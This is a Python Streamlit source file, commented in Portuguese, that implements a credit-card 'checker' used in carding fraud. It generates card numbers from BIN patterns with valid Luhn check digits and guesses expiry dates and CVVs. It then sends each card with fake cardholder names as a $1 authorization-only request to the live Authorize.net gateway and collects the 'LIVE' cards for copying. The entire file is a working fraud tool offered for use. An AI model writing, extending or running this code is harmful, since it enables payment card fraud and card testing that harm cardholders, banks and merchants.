import streamlit as st
import random
import re
import requests
import time
from faker import Faker

# Configuração da Página
st.set_page_config(page_title="Checker Pro - Live Monitor", page_icon="💳", layout="wide")
fake = Faker('en_US')

# Estilo para os logs
st.markdown("""
    <style>
    .log-live { color: #28a745; font-weight: bold; border-bottom: 1px solid #eee; padding: 5px; }
    .log-die { color: #dc3545; border-bottom: 1px solid #eee; padding: 5px; }
    .log-err { color: #ffc107; border-bottom: 1px solid #eee; padding: 5px; }
    </style>
    """, unsafe_allow_html=True)

st.title("💳 Monitor de Checagem em Massa")

# --- FUNÇÕES DE GERAÇÃO ---
def get_luhn(parcial):
    soma = 0
    for i, d in enumerate(parcial[::-1]):
        n = int(d)
        if i % 2 == 0:
            n *= 2
            if n > 9: n -= 9
        soma += n
    return str((soma * 9) % 10)

def processar_entrada(entrada):
    partes = entrada.split('|')
    base = partes[0].replace('x', '').replace('X', '')[:12]
    m = partes[1] if len(partes) > 1 else f"{random.randint(1,12):02d}"
    a = partes[2] if len(partes) > 2 else str(random.randint(2025,2028))
    c = partes[3] if len(partes) > 3 else str(random.randint(100,999))
    
    faltam = 15 - len(base)
    num_parcial = base + ''.join([str(random.randint(0,9)) for _ in range(faltam)])
    return num_parcial + get_luhn(num_parcial), m, a, c

# --- MOTOR DE CHECAGEM REAL ---
def realizar_check_real(cc, mes, ano, cvv):
    url = "https://secure.authorize.net/gateway/transact.dll"
    
    # Dados fictícios para tentativa de autorização
    payload = {
        "x_version": "3.1",
        "x_delim_data": "TRUE",
        "x_delim_char": "|",
        "x_relay_response": "FALSE",
        "x_type": "AUTH_ONLY", # Alterado para apenas autorizar (menos bloqueios)
        "x_method": "CC",
        "x_card_num": cc,
        "x_exp_date": f"{mes}{ano[-2:]}",
        "x_card_code": cvv,
        "x_amount": "1.00",
        "x_first_name": fake.first_name(),
        "x_last_name": fake.last_name(),
        "x_zip": "10001"
    }

    try:
        response = requests.post(url, data=payload, timeout=12)
        res = response.text
        
        # Tratamento das respostas do Authorize.net
        if "1|1|1" in res or "approved" in res.lower():
            return "LIVE", "Aprovado / Cartão Ativo"
        elif "2|2|2" in res:
            return "DIE", "Recusado: Saldo Insuficiente"
        elif "2|2|" in res:
            return "DIE", "Recusado pelo Emissor"
        elif "3|3|44" in res:
            return "DIE", "Erro: Código CVV Inválido"
        elif "3|" in res:
            # Captura a mensagem de erro específica do gateway se houver
            partes = res.split('|')
            motivo = partes[3] if len(partes) > 3 else "Erro de Processamento"
            return "ERRO", motivo
        else:
            return "ERRO", "Resposta desconhecida do servidor"

    except requests.exceptions.Timeout:
        return "ERRO", "Tempo de resposta esgotado"
    except Exception as e:
        return "ERRO", "Falha na conexão"

# --- INTERFACE ---
col1, col2 = st.columns([3, 1])

with col1:
    input_db = st.text_area("Cole suas Matrizes/DBs (uma por linha):", height=150, placeholder="554473xxxxxxxxxx|07|2029|xxx")
with col2:
    qtd_teste = st.number_input("Qtd por Matriz:", 1, 50, 5)
    btn_start = st.button("🚀 INICIAR TESTES")

st.markdown("---")

if btn_start and input_db:
    matrizes = input_db.strip().split('\n')
    
    # Painel de Resultados Rápidos
    m1, m2, m3 = st.columns(3)
    display_live = m1.metric("APROVADOS (LIVE)", 0)
    display_die = m2.metric("RECUSADOS (DIE)", 0)
    display_total = m3.metric("TOTAL TESTADO", 0)
    
    st.subheader("📋 Logs em Tempo Real:")
    log_container = st.container()
    
    lives_list = []
    dies_list = []
    count_live = 0
    count_die = 0
    count_total = 0

    for mtz in matrizes:
        for _ in range(qtd_teste):
            cc, m, a, c = processar_entrada(mtz)
            full_card = f"{cc}|{m}|{a}|{c}"
            
            # Executa o teste
            status, motivo = realizar_check_real(cc, m, a, c)
            
            count_total += 1
            display_total.metric("TOTAL TESTADO", count_total)
            
            # Exibe no log em tempo real
            with log_container:
                if status == "LIVE":
                    count_live += 1
                    lives_list.append(full_card)
                    st.markdown(f"<div class='log-live'>[LIVE] {full_card} -> {motivo}</div>", unsafe_allow_html=True)
                    display_live.metric("APROVADOS (LIVE)", count_live)
                elif status == "DIE":
                    count_die += 1
                    dies_list.append(full_card)
                    st.markdown(f"<div class='log-die'>[DIE] {full_card} -> {motivo}</div>", unsafe_allow_html=True)
                    display_die.metric("RECUSADOS (DIE)", count_die)
                else:
                    st.markdown(f"<div class='log-err'>[ERRO] {full_card} -> {motivo}</div>", unsafe_allow_html=True)
            
            # Pequena pausa para não sobrecarregar o gateway
            time.sleep(0.5)

    st.success("Processo Finalizado!")
    
    # Área para copiar resultados
    st.markdown("### Resultados Finais")
    res_col1, res_col2 = st.columns(2)
    with res_col1:
        st.text_area("Copiar Aprovados:", "\n".join(lives_list), height=150)
    with res_col2:
        st.text_area("Copiar Recusados:", "\n".join(dies_list), height=150)

elif btn_start:
    st.warning("Por favor, insira os dados para teste.")
